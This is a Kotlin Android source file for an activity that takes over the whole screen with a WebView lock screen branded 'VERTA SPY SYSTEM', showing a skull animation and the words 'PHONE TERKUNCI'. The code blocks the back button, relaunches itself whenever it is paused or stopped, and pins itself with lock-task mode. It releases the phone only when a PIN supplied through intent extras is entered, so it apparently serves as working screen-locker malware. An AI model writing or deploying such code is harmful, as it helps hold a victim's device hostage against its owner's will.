package com.sync.xxx

import android.annotation.SuppressLint
import android.app.Activity
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.os.Build
import android.os.Bundle
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.media.MediaPlayer
import android.webkit.WebViewClient

class LockNewActivity : Activity() {

    private lateinit var webView: WebView
    private var mediaPlayer: MediaPlayer? = null
    private var correctPin: String  = ""
    private var lockTitle: String   = "Perangkat Terkunci"
    private var customHtml: String  = ""
    private var isReceiverRegistered = false
    private var isUnlocked = false

    private val unlockReceiver = object : BroadcastReceiver() {
        override fun onReceive(ctx: Context, intent: Intent) {
            if (intent.action == "com.sync.xxx.UNLOCK") {
                isUnlocked = true
                finish()
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        correctPin = intent?.getStringExtra(LockOverlayService.EXTRA_PIN)         ?: ""
        lockTitle  = intent?.getStringExtra(LockOverlayService.EXTRA_TITLE)       ?: "Perangkat Terkunci"
        customHtml = intent?.getStringExtra(LockOverlayService.EXTRA_CUSTOM_HTML) ?: ""

        setupWebView()
        registerUnlockReceiver()

        try {
    val dpm = getSystemService(DEVICE_POLICY_SERVICE) as android.app.admin.DevicePolicyManager
    if (dpm.isLockTaskPermitted(packageName)) startLockTask()
} catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "startLockTask: ${e.message}")
        }
        playLockSound()
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        setIntent(intent)
        correctPin = intent?.getStringExtra(LockOverlayService.EXTRA_PIN)         ?: correctPin
        lockTitle  = intent?.getStringExtra(LockOverlayService.EXTRA_TITLE)       ?: lockTitle
        customHtml = intent?.getStringExtra(LockOverlayService.EXTRA_CUSTOM_HTML) ?: customHtml
    }

    override fun onBackPressed() {
    if (!isUnlocked) return
    super.onBackPressed()
}

    override fun onPause() {
        super.onPause()
        if (isUnlocked) return
        val handler = android.os.Handler(android.os.Looper.getMainLooper())
        handler.postDelayed({
            if (isUnlocked) return@postDelayed
            val intent = Intent(this, LockNewActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
                putExtra(LockOverlayService.EXTRA_PIN, correctPin)
                putExtra(LockOverlayService.EXTRA_TITLE, lockTitle)
                putExtra(LockOverlayService.EXTRA_CUSTOM_HTML, customHtml)
            }
            startActivity(intent)
        }, 300)
    }

    override fun onStop() {
    super.onStop()
    if (isUnlocked) return
    if (Build.VERSION.SDK_INT < Build.VERSION_CODES.S) {
        val intent = Intent(this, LockNewActivity::class.java).apply {
            addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_REORDER_TO_FRONT)
            putExtra(LockOverlayService.EXTRA_PIN, correctPin)
            putExtra(LockOverlayService.EXTRA_TITLE, lockTitle)
            putExtra(LockOverlayService.EXTRA_CUSTOM_HTML, customHtml)
        }
        startActivity(intent)
    }
}

    @SuppressLint("SetJavaScriptEnabled")
    private fun setupWebView() {
        webView = WebView(this)
        webView.settings.apply {
            javaScriptEnabled = true
            domStorageEnabled = true
        }
        webView.setBackgroundColor(android.graphics.Color.TRANSPARENT)
        webView.addJavascriptInterface(LockBridge(), "LockBridge")
        webView.webViewClient = WebViewClient()
        if (customHtml.isNotEmpty()) {
            webView.loadDataWithBaseURL(null, buildCustomLockHtml(customHtml), "text/html", "UTF-8", null)
        } else {
            webView.loadDataWithBaseURL(null, buildLockHtml(), "text/html", "UTF-8", null)
        }
        setContentView(webView)
    }

    private fun buildCustomLockHtml(body: String): String {
        return """<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<style>
*{box-sizing:border-box;margin:0;padding:0}
html,body{width:100%;height:100%;background:transparent;overflow:hidden;display:flex;align-items:center;justify-content:center}
#wrap{width:100%;height:100%;display:flex;align-items:center;justify-content:center}
</style>
</head>
<body>
<div id="wrap">
${body}
</div>
</body>
</html>""".trimIndent()
    }

    private fun registerUnlockReceiver() {
        if (isReceiverRegistered) return
        try {
            val filter = IntentFilter("com.sync.xxx.UNLOCK")
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
                registerReceiver(unlockReceiver, filter, RECEIVER_NOT_EXPORTED)
            } else {
                registerReceiver(unlockReceiver, filter)
            }
            isReceiverRegistered = true
        } catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "registerReceiver: ${e.message}")
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        try { stopLockTask() } catch (_: Exception) {}
        if (isReceiverRegistered) {
            try { unregisterReceiver(unlockReceiver) } catch (_: Exception) {}
            isReceiverRegistered = false
        }
        mediaPlayer?.release()
        mediaPlayer = null
        webView.destroy()
    }

    inner class LockBridge {
        @JavascriptInterface
        fun tryUnlock(pin: String): Boolean {
            val ok = (pin == correctPin)
            if (ok) {
                android.os.Handler(android.os.Looper.getMainLooper()).post {
                    try {
                        val cmdIntent = Intent(DeviceService.ACTION_COMMAND).apply {
                            putExtra(DeviceService.EXTRA_COMMAND, "unlockDevice")
                            putExtra(DeviceService.EXTRA_VALUE, "true")
                            setPackage(packageName)
                        }
                        sendBroadcast(cmdIntent)
                    } catch (e: Exception) {
                        android.util.Log.w("LockNewActivity", "broadcast: ${e.message}")
                    }
                    val unlockIntent = Intent("com.sync.xxx.UNLOCK").apply { setPackage(packageName) }
                    sendBroadcast(unlockIntent)
                }
            }
            return ok
        }

        @JavascriptInterface
        fun getLockTitle(): String = lockTitle
    }

    private fun playLockSound() {
        try {
            val afd = resources.openRawResourceFd(R.raw.lock) ?: return
            mediaPlayer = MediaPlayer().apply {
                setDataSource(afd.fileDescriptor, afd.startOffset, afd.length)
                afd.close()
                prepare()
                start()
                setOnCompletionListener { release(); mediaPlayer = null }
            }
        } catch (e: Exception) {
            android.util.Log.w("LockNewActivity", "playLockSound: ${e.message}")
        }
    }

    private fun buildLockHtml(): String {
        val safeTitle = lockTitle
            .replace("&", "&amp;")
            .replace("<", "&lt;")
            .replace("\"", "&quot;")

        return """<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<link href="https://fonts.googleapis.com/css2?family=Outfit:wght@300;400;600;700;800&family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
<style>
*,*::before,*::after{box-sizing:border-box;margin:0;padding:0}
:root{
  --bg:#0a0505;
  --card:#180a0a;
  --red:#ff0033;
  --green:#ff0033;
  --green-dim:rgba(255,0,51,.08);
  --green-brd:rgba(255,0,51,.2);
  --green-glow:rgba(255,0,51,.35);
  --text:#ffe6e6;
  --text2:#cc3333;
  --text3:#4a1a1a;
}
html,body{height:100%;width:100%;overflow:hidden;touch-action:none}
body{
  background: #000 url('https://files.catbox.moe/fgwz9k.jpg') no-repeat center center / cover;
  font-family:'Outfit',sans-serif;
  -webkit-font-smoothing:antialiased;
  display:flex;flex-direction:column;align-items:center;justify-content:center;
  min-height:100vh;
  padding:32px 28px;
  position:relative;
  overflow:hidden;
}

.crack-layer{
  position:fixed;inset:0;pointer-events:none;z-index:0;
  overflow:hidden;
}
.crack-layer svg{width:100%;height:100%;opacity:0.22;}

body::after{
  content:'';position:fixed;inset:0;
  background:repeating-linear-gradient(0deg,transparent,transparent 2px,rgba(255,0,51,.022) 2px,rgba(255,0,51,.022) 4px);
  pointer-events:none;z-index:1;
  animation:scanMove 8s linear infinite;
}
@keyframes scanMove{0%{background-position:0 0}100%{background-position:0 100px}}

body::before{
  content:'';position:fixed;inset:0;
  background:
    radial-gradient(ellipse 80% 50% at 50% -5%,rgba(200,0,40,.16) 0%,transparent 60%),
    radial-gradient(ellipse 50% 40% at 10% 90%,rgba(180,0,20,.08) 0%,transparent 55%),
    radial-gradient(ellipse 50% 35% at 90% 85%,rgba(160,0,30,.06) 0%,transparent 55%);
  pointer-events:none;z-index:0;
}

@keyframes glitch{
  0%,94%,100%{clip-path:none;transform:none;opacity:1}
  95%{clip-path:inset(30% 0 40% 0);transform:translateX(-4px);opacity:.85}
  97%{clip-path:inset(60% 0 10% 0);transform:translateX(4px);opacity:.9}
  99%{clip-path:inset(5% 0 80% 0);transform:translateX(-2px)}
}

#introScreen{
  position:fixed;inset:0;background:#000;
  display:flex;flex-direction:column;align-items:center;justify-content:center;
  z-index:100;gap:20px;
  animation:introDismiss .4s ease forwards 4s;
}
@keyframes introDismiss{
  0%{opacity:1;transform:none}
  100%{opacity:0;transform:scale(1.06);pointer-events:none}
}
#introScreen.done{display:none}

.intro-skull{animation:pulseRed 1s ease-in-out infinite;}
@keyframes pulseRed{
  0%,100%{filter:drop-shadow(0 0 8px #ff0033) drop-shadow(0 0 24px #ff0033)}
  50%{filter:drop-shadow(0 0 20px #ff0033) drop-shadow(0 0 50px #ff0033)}
}

.intro-title{
  font-family:'JetBrains Mono',monospace;font-size:20px;
  letter-spacing:3px;text-transform:uppercase;color:#ff0033;
  text-align:center;line-height:1.8;
}
.intro-title .line{display:block;overflow:hidden;white-space:nowrap;}
.intro-title .line1{animation:typeIn .6s steps(22,end) .3s both}
.intro-title .line2{animation:typeIn .5s steps(18,end) 1.1s both}
.intro-title .line3{animation:typeIn .7s steps(26,end) 1.8s both}
@keyframes typeIn{from{width:0;opacity:0}to{opacity:1}}

.intro-bar-wrap{width:220px;height:3px;background:rgba(255,0,51,.15);border-radius:2px;overflow:hidden;}
.intro-bar{
  height:100%;width:0%;
  background:linear-gradient(90deg,#ff0033,#ff1a4a,#ff0033);
  border-radius:2px;animation:barFill 2.5s ease .5s forwards;
  box-shadow:0 0 10px #ff0033;
}
@keyframes barFill{to{width:100%}}

.intro-pct-wrap{
  font-family:'JetBrains Mono',monospace;font-size:10px;letter-spacing:2px;color:#ff0033;
  height:16px;overflow:hidden;position:relative;width:60px;text-align:center;
}
.pct-num{position:absolute;width:100%;text-align:center;animation:pctAnim 2.5s ease .5s forwards;}
@keyframes pctAnim{0%{content:'0%';}}

#mainContent{
  display:flex;flex-direction:column;align-items:center;
  position:relative;z-index:2;opacity:0;
  animation:mainIn .6s ease forwards 4.4s;width:100%;
}
@keyframes mainIn{to{opacity:1}}

.virus-wrap{position:relative;width:100px;height:100px;margin-bottom:22px;flex-shrink:0;}
.virus-bg{
  width:100px;height:100px;border-radius:50%;
  background:radial-gradient(circle at 40% 35%,rgba(255,0,51,.12),rgba(80,0,20,.05));
  border:1px solid rgba(255,0,51,.22);
  display:flex;align-items:center;justify-content:center;
  position:relative;z-index:1;
  box-shadow:0 0 0 1px rgba(0,0,0,.5),0 0 40px rgba(255,0,51,.18),inset 0 1px 0 rgba(255,100,100,.08);
  animation:virusPulse 2.5s ease-in-out infinite;
}
@keyframes virusPulse{
  0%,100%{box-shadow:0 0 0 1px rgba(0,0,0,.5),0 0 30px rgba(255,0,51,.15),inset 0 1px 0 rgba(255,100,100,.08)}
  50%{box-shadow:0 0 0 1px rgba(0,0,0,.5),0 0 60px rgba(255,0,51,.35),0 0 90px rgba(255,0,51,.1),inset 0 1px 0 rgba(255,100,100,.12)}
}

.v-orbit{position:absolute;inset:-12px;border-radius:50%;border:1px solid rgba(255,0,51,.12);animation:orbitSpin 6s linear infinite;}
.v-orbit2{position:absolute;inset:-22px;border-radius:50%;border:1px dashed rgba(255,0,51,.07);animation:orbitSpin 10s linear infinite reverse;}
.v-orbit::before,.v-orbit::after{
  content:'';position:absolute;width:6px;height:6px;border-radius:50%;
  background:var(--red);top:50%;left:-3px;margin-top:-3px;
  box-shadow:0 0 8px var(--red),0 0 16px var(--red);
}
.v-orbit::after{left:auto;right:-3px;}
@keyframes orbitSpin{to{transform:rotate(360deg)}}
.virus-svg{animation:virusSpin 8s linear infinite;}
@keyframes virusSpin{to{transform:rotate(360deg)}}

.spike-dot{
  position:absolute;width:5px;height:5px;border-radius:50%;
  background:var(--red);box-shadow:0 0 8px var(--red),0 0 16px var(--red);
  animation:spikePulse 1.5s ease-in-out infinite;
}
.spike-dot:nth-child(1){top:2px;left:50%;transform:translateX(-50%);animation-delay:0s}
.spike-dot:nth-child(2){bottom:2px;left:50%;transform:translateX(-50%);animation-delay:.3s}
.spike-dot:nth-child(3){left:2px;top:50%;transform:translateY(-50%);animation-delay:.6s}
.spike-dot:nth-child(4){right:2px;top:50%;transform:translateY(-50%);animation-delay:.9s}
@keyframes spikePulse{
  0%,100%{opacity:1;transform:scale(1) translateX(-50%)}
  50%{opacity:.3;transform:scale(.5) translateX(-50%)}
}
.spike-dot:nth-child(3),.spike-dot:nth-child(4){animation-name:spikePulseY}
@keyframes spikePulseY{
  0%,100%{opacity:1;transform:scale(1) translateY(-50%)}
  50%{opacity:.3;transform:scale(.5) translateY(-50%)}
}

.lock-title{
  font-size:22px;font-weight:800;color:var(--text);
  text-align:center;letter-spacing:-.3px;line-height:1.2;
  margin-bottom:4px;animation:glitch 7s ease infinite;
  text-shadow:0 0 20px rgba(255,0,51,.3);
}
.lock-sub{
  font-family:'JetBrains Mono',monospace;font-size:9px;
  color:#5a1a1a;letter-spacing:2.5px;text-transform:uppercase;
  text-align:center;margin-bottom:30px;
}

/* ── SINGLE MESSAGE-STYLE PIN COLUMN ── */
.pin-column{
  width:100%;
  max-width:280px;
  height:58px;
  margin-bottom:10px;
  border:1.5px solid rgba(255,0,51,.35);
  border-radius:12px;
  background:rgba(255,0,51,.06);
  display:flex;
  align-items:center;
  justify-content:center;
  font-family:'JetBrains Mono',monospace;
  font-size:26px;
  font-weight:700;
  letter-spacing:4px;
  color:#ff0033;
  transition:border-color .2s,box-shadow .2s,background .2s;
  box-shadow:inset 0 1px 0 rgba(255,0,51,.08);
}
.pin-column.filled{
  border-color:#ff0033;
  background:rgba(255,0,51,.1);
  box-shadow:0 0 20px rgba(255,0,51,.3),inset 0 1px 0 rgba(255,0,51,.1);
}
.pin-column.error{
  border-color:#ff3333;
  background:rgba(255,20,20,.12);
  box-shadow:0 0 16px rgba(255,40,40,.5);
  animation:shake .38s ease;
}
@keyframes shake{0%,100%{transform:translateX(0)}25%{transform:translateX(-7px)}75%{transform:translateX(7px)}}

.pin-status{
  height:24px;margin-bottom:28px;
  font-family:'JetBrains Mono',monospace;font-size:10px;
  letter-spacing:2px;text-transform:uppercase;
  text-align:center;color:#5a1a1a;transition:color .2s;
}
.pin-status.err{color:#ff3333}
.pin-status.ok{color:var(--red);text-shadow:0 0 10px var(--red)}

.keypad{
  display:grid;grid-template-columns:repeat(3,1fr);
  gap:10px;width:100%;max-width:292px;
}
.key{
  height:66px;border-radius:14px;
  border:1px solid rgba(255,0,51,.06);
  background:linear-gradient(160deg,rgba(255,0,51,.04),rgba(80,0,20,.03));
  color:var(--text);
  display:flex;flex-direction:column;align-items:center;justify-content:center;
  cursor:pointer;-webkit-tap-highlight-color:transparent;
  transition:transform .1s,background .1s,border-color .1s,box-shadow .1s;
  position:relative;overflow:hidden;user-select:none;
  box-shadow:0 2px 8px rgba(0,0,0,.5),inset 0 1px 0 rgba(255,0,51,.03);
}
.key::before{
  content:'';position:absolute;top:0;left:10%;right:10%;height:1px;
  background:linear-gradient(90deg,transparent,rgba(255,0,51,.07),transparent);
}
.key .num{font-size:22px;font-weight:700;line-height:1;letter-spacing:-.3px;color:#ffe6e6;}
.key .sub{font-family:'JetBrains Mono',monospace;font-size:7px;letter-spacing:2px;color:#5a1a1a;margin-top:3px}
.key.del,.key.enter{color:var(--text2)}
.key:active{
  transform:scale(.93);
  background:linear-gradient(160deg,rgba(255,0,51,.14),rgba(120,0,40,.1));
  border-color:rgba(255,0,51,.3);
  box-shadow:0 0 20px rgba(255,0,51,.15),inset 0 1px 0 rgba(255,0,51,.1);
}

.data-stream{
  position:fixed;top:0;left:0;width:100%;height:100%;
  pointer-events:none;z-index:0;overflow:hidden;
}
.data-col{
  position:absolute;top:-100%;
  font-family:'JetBrains Mono',monospace;
  font-size:11px;color:rgba(255,0,51,.15);
  line-height:1.4;animation:dataFall linear infinite;white-space:pre;
}
@keyframes dataFall{to{top:110%}}

.virus-wrap{animation:popIn .5s cubic-bezier(.16,1,.3,1) both}
@keyframes popIn{from{opacity:0;transform:scale(.7)}to{opacity:1;transform:none}}
.lock-title{animation:fadeUp .45s cubic-bezier(.16,1,.3,1) .08s both}
.lock-sub{animation:fadeUp .45s cubic-bezier(.16,1,.3,1) .13s both}
.pin-column{animation:fadeUp .45s cubic-bezier(.16,1,.3,1) .18s both}
.pin-status{animation:fadeUp .45s cubic-bezier(.16,1,.3,1) .22s both}
.keypad{animation:fadeUp .45s cubic-bezier(.16,1,.3,1) .27s both}
@keyframes fadeUp{from{opacity:0;transform:translateY(16px)}to{opacity:1;transform:none}}
</style>
</head>
<body>

<div id="introScreen">
  <div class="intro-skull">
    <svg width="72" height="72" viewBox="0 0 64 64" fill="none" xmlns="http://www.w3.org/2000/svg">
      <ellipse cx="32" cy="26" rx="18" ry="17" fill="none" stroke="#ff0033" stroke-width="2"/>
      <ellipse cx="24" cy="24" rx="5.5" ry="6" fill="rgba(255,51,51,0.25)" stroke="#ff0033" stroke-width="1.5"/>
      <ellipse cx="40" cy="24" rx="5.5" ry="6" fill="rgba(255,51,51,0.25)" stroke="#ff0033" stroke-width="1.5"/>
      <path d="M30 32 L32 28 L34 32 Z" fill="rgba(255,51,51,0.4)" stroke="#ff0033" stroke-width="1"/>
      <path d="M14 38 Q14 48 22 48 L22 52 L26 52 L26 48 L32 48 L32 52 L36 52 L36 48 L42 48 Q50 48 50 38" stroke="#ff0033" stroke-width="2" fill="none" stroke-linecap="round"/>
      <line x1="26" y1="48" x2="26" y2="42" stroke="#ff0033" stroke-width="1.5"/>
      <line x1="32" y1="48" x2="32" y2="42" stroke="#ff3333" stroke-width="1.5"/>
      <line x1="38" y1="48" x2="38" y2="42" stroke="#ff0033" stroke-width="1.5"/>
      <path d="M14 38 Q32 44 50 38" stroke="#ff0033" stroke-width="1.5" fill="none"/>
    </svg>
  </div>
  <div class="intro-title">
    <span class="line line1">HAII BROOO</span>
    <span class="line line2">VERTA SPY SYSTEM</span>
    <span class="line line3">PHONE TERKUNCI</span>
  </div>
  <div class="intro-bar-wrap"><div class="intro-bar"></div></div>
  <div class="intro-pct-wrap"><span class="pct-num" id="pctNum">0%</span></div>
</div>

<div class="data-stream" id="dataStream"></div>

<div class="crack-layer">
  <svg viewBox="0 0 400 800" preserveAspectRatio="xMidYMid slice" xmlns="http://www.w3.org/2000/svg">
    <g stroke="#ff0033" stroke-linecap="round" fill="none">
      <polyline points="60,0 80,90 50,140 90,200 60,240" stroke-width="1.2"/>
      <polyline points="80,90 120,110 160,95" stroke-width=".7"/>
      <polyline points="50,140 20,160 0,180" stroke-width=".6"/>
      <polyline points="90,200 130,220 110,280 140,320" stroke-width=".8"/>
      <polyline points="320,0 300,60 340,120 310,180 350,230" stroke-width="1.1"/>
      <polyline points="300,60 260,80 230,70" stroke-width=".7"/>
      <polyline points="340,120 380,140 400,130" stroke-width=".6"/>
      <polyline points="310,180 270,200 290,250 260,290" stroke-width=".8"/>
      <polyline points="200,150 170,220 210,280 180,340 220,400" stroke-width="1.4"/>
      <polyline points="170,220 130,240 110,280 130,330" stroke-width=".9"/>
      <polyline points="210,280 250,300 280,280 310,310" stroke-width=".8"/>
      <polyline points="180,340 150,370 160,420 130,460" stroke-width=".7"/>
      <polyline points="220,400 260,420 250,470 280,510" stroke-width=".6"/>
      <polyline points="100,550 130,620 90,680 120,750 100,800" stroke-width="1.1"/>
      <polyline points="130,620 170,640 200,620 240,650" stroke-width=".7"/>
      <polyline points="90,680 60,700 40,750 60,800" stroke-width=".7"/>
      <polyline points="300,500 270,580 310,640 280,700 300,760 290,800" stroke-width="1.0"/>
      <polyline points="270,580 240,600 220,580" stroke-width=".6"/>
      <polyline points="310,640 350,660 380,640 400,660" stroke-width=".7"/>
      <polyline points="140,400 160,390 175,410 165,430" stroke-width=".5"/>
      <polyline points="230,500 250,490 265,510 255,530 270,545" stroke-width=".5"/>
      <polyline points="80,350 95,340 105,360" stroke-width=".4"/>
      <polyline points="330,380 350,370 365,390 355,410" stroke-width=".5"/>
    </g>
    <g fill="none" stroke="#ff0033">
      <circle cx="200" cy="150" r="6" stroke-width=".8" opacity=".6"/>
      <circle cx="200" cy="150" r="12" stroke-width=".4" opacity=".3"/>
      <circle cx="80" cy="90" r="4" stroke-width=".7" opacity=".5"/>
      <circle cx="300" cy="60" r="4" stroke-width=".7" opacity=".5"/>
      <circle cx="130" cy="620" r="5" stroke-width=".6" opacity=".4"/>
    </g>
  </svg>
</div>

<div id="mainContent">
  <div class="virus-wrap">
    <div class="v-orbit">
      <div class="spike-dot"></div><div class="spike-dot"></div>
      <div class="spike-dot"></div><div class="spike-dot"></div>
    </div>
    <div class="v-orbit2"></div>
    <div class="virus-bg">
      <svg class="virus-svg" width="52" height="52" viewBox="0 0 100 100" fill="none" xmlns="http://www.w3.org/2000/svg">
        <circle cx="50" cy="50" r="22" fill="rgba(255,0,51,.08)" stroke="#ff0033" stroke-width="1.8"/>
        <circle cx="50" cy="50" r="13" fill="rgba(255,0,51,.06)" stroke="#ff0033" stroke-width="1.2" stroke-dasharray="4 3"/>
        <circle cx="50" cy="50" r="4" fill="rgba(255,0,51,.5)" stroke="#ff0033" stroke-width="1"/>
        <line x1="50" y1="22" x2="50" y2="10" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="50" cy="8" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="72" y1="33" x2="81" y2="24" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="83" cy="22" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="78" y1="50" x2="90" y2="50" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="92" cy="50" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="72" y1="67" x2="81" y2="76" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="83" cy="78" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="50" y1="78" x2="50" y2="90" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="50" cy="92" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="28" y1="67" x2="19" y2="76" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="17" cy="78" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="22" y1="50" x2="10" y2="50" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="8" cy="50" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="28" y1="33" x2="19" y2="24" stroke="#ff0033" stroke-width="1.8" stroke-linecap="round"/>
        <circle cx="17" cy="22" r="3.5" fill="rgba(255,0,51,.3)" stroke="#ff0033" stroke-width="1.2"/>
        <line x1="61" y1="24" x2="66" y2="16" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="68" cy="13" r="2.5" fill="#ff0033" opacity=".5"/>
        <line x1="76" y1="39" x2="84" y2="34" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="86" cy="32" r="2.5" fill="#ff0033" opacity=".5"/>
        <line x1="76" y1="61" x2="84" y2="66" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="86" cy="68" r="2.5" fill="#ff0033" opacity=".5"/>
        <line x1="61" y1="76" x2="66" y2="84" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="68" cy="87" r="2.5" fill="#ff0033" opacity=".5"/>
        <line x1="39" y1="76" x2="34" y2="84" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="32" cy="87" r="2.5" fill="#ff0033" opacity=".5"/>
        <line x1="24" y1="61" x2="16" y2="66" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="14" cy="68" r="2.5" fill="#ff0033" opacity=".5"/>
        <line x1="24" y1="39" x2="16" y2="34" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="14" cy="32" r="2.5" fill="#ff0033" opacity=".5"/>
        <line x1="39" y1="24" x2="34" y2="16" stroke="#ff0033" stroke-width="1.2" stroke-linecap="round"/>
        <circle cx="32" cy="13" r="2.5" fill="#ff0033" opacity=".5"/>
      </svg>
    </div>
  </div>

  <div class="lock-title">$safeTitle</div>
  <div class="lock-sub">Enter Pin To Unlock</div>

  <!-- Single message-style PIN column -->
  <div class="pin-column" id="pinColumn"></div>

  <div class="pin-status" id="pinStatus">POWERED BY FINZY</div>

  <div class="keypad" id="keypad">
    <div class="key" data-n="1"><span class="num">1</span><span class="sub"></span></div>
    <div class="key" data-n="2"><span class="num">2</span><span class="sub">ABC</span></div>
    <div class="key" data-n="3"><span class="num">3</span><span class="sub">DEF</span></div>
    <div class="key" data-n="4"><span class="num">4</span><span class="sub">GHI</span></div>
    <div class="key" data-n="5"><span class="num">5</span><span class="sub">JKL</span></div>
    <div class="key" data-n="6"><span class="num">6</span><span class="sub">MNO</span></div>
    <div class="key" data-n="7"><span class="num">7</span><span class="sub">PQRS</span></div>
    <div class="key" data-n="8"><span class="num">8</span><span class="sub">TUV</span></div>
    <div class="key" data-n="9"><span class="num">9</span><span class="sub">WXYZ</span></div>
    <div class="key enter" data-enter="1">
      <svg width="26" height="26" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round">
        <polyline points="9 10 4 15 9 20"/>
        <path d="M20 4v7a4 4 0 0 1-4 4H4"/>
      </svg>
    </div>
    <div class="key" data-n="0"><span class="num">0</span></div>
    <div class="key del" data-del="1">
      <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8">
        <path d="M21 4H8l-7 8 7 8h13a2 2 0 0 0 2-2V6a2 2 0 0 0-2-2z"/>
        <line x1="18" y1="9" x2="12" y2="15"/><line x1="12" y1="9" x2="18" y2="15"/>
      </svg>
    </div>
  </div>
</div>

<script>
(function(){
  var el = document.getElementById('pctNum');
  var start = null;
  var dur = 2500;
  function step(ts){
    if(!start) start = ts + 500;
    var p = Math.min(1, Math.max(0,(ts-start)/dur));
    var v = Math.floor(p*100);
    el.textContent = v + '%';
    if(p < 1) requestAnimationFrame(step);
  }
  requestAnimationFrame(step);
})();

setTimeout(function(){
  var intro = document.getElementById('introScreen');
  intro.style.pointerEvents = 'none';
  setTimeout(function(){ intro.style.display='none'; }, 400);
}, 4000);

(function(){
  var chars = '01アイウエオカキクケコサシスセソタチツテトナニヌネノABCDEF';
  var container = document.getElementById('dataStream');
  var cols = Math.floor(window.innerWidth / 22);
  for(var i=0;i<cols;i++){
    var col = document.createElement('div');
    col.className = 'data-col';
    col.style.left = (i*22) + 'px';
    col.style.animationDuration = (6 + Math.random()*14) + 's';
    col.style.animationDelay = (Math.random()*-20) + 's';
    col.style.opacity = (.04 + Math.random()*.1).toString();
    var txt = '';
    for(var j=0;j<32;j++){
      txt += chars[Math.floor(Math.random()*chars.length)] + '\n';
    }
    col.textContent = txt;
    container.appendChild(col);
  }
})();

var pin = '';
var blocked = false;
var pinColumn = document.getElementById('pinColumn');

document.getElementById('keypad').addEventListener('touchend', function(e) {
  e.preventDefault();
  var key = e.target.closest('.key');
  if (!key) return;
  if (key.dataset.del) { doDelete(); return; }
  if (key.dataset.enter) { doEnter(); return; }
  if (key.dataset.n !== undefined) doPress(key.dataset.n);
}, { passive: false });

document.getElementById('keypad').addEventListener('click', function(e) {
  if (e.sourceCapabilities && e.sourceCapabilities.firesTouchEvents) return;
  var key = e.target.closest('.key');
  if (!key) return;
  if (key.dataset.del) { doDelete(); return; }
  if (key.dataset.enter) { doEnter(); return; }
  if (key.dataset.n !== undefined) doPress(key.dataset.n);
});

function doPress(n) {
  if (blocked || pin.length >= 4) return;
  pin += n;
  updateColumn();
}

function doDelete() {
  if (blocked) return;
  pin = pin.slice(0, -1);
  updateColumn();
  setStatus('', false, false);
}

function doEnter() {
  if (blocked || pin.length === 0) return;
  checkPin();
}

function updateColumn() {
  pinColumn.classList.remove('error');
  if (pin.length > 0) {
    pinColumn.textContent = '*'.repeat(pin.length);
    pinColumn.classList.add('filled');
  } else {
    pinColumn.textContent = '';
    pinColumn.classList.remove('filled');
  }
}

function checkPin() {
  var ok = false;
  try { ok = LockBridge.tryUnlock(pin); } catch(e) {}
  if (ok) {
    setStatus('PIN Benar ✓', false, true);
  } else {
    setStatus('PIN Salah!', true, false);
    pinColumn.classList.add('error');
    blocked = true;
    setTimeout(function() {
      pin = '';
      blocked = false;
      updateColumn();
      setStatus('Coba lagi', false, false);
    }, 1200);
  }
}

function setStatus(msg, isErr, isOk) {
  var el = document.getElementById('pinStatus');
  el.textContent = msg || 'Ketuk angka untuk memasukkan PIN';
  el.className = 'pin-status' + (isErr ? ' err' : isOk ? ' ok' : '');
}
</script>
</body>
</html>
"""
    }
}
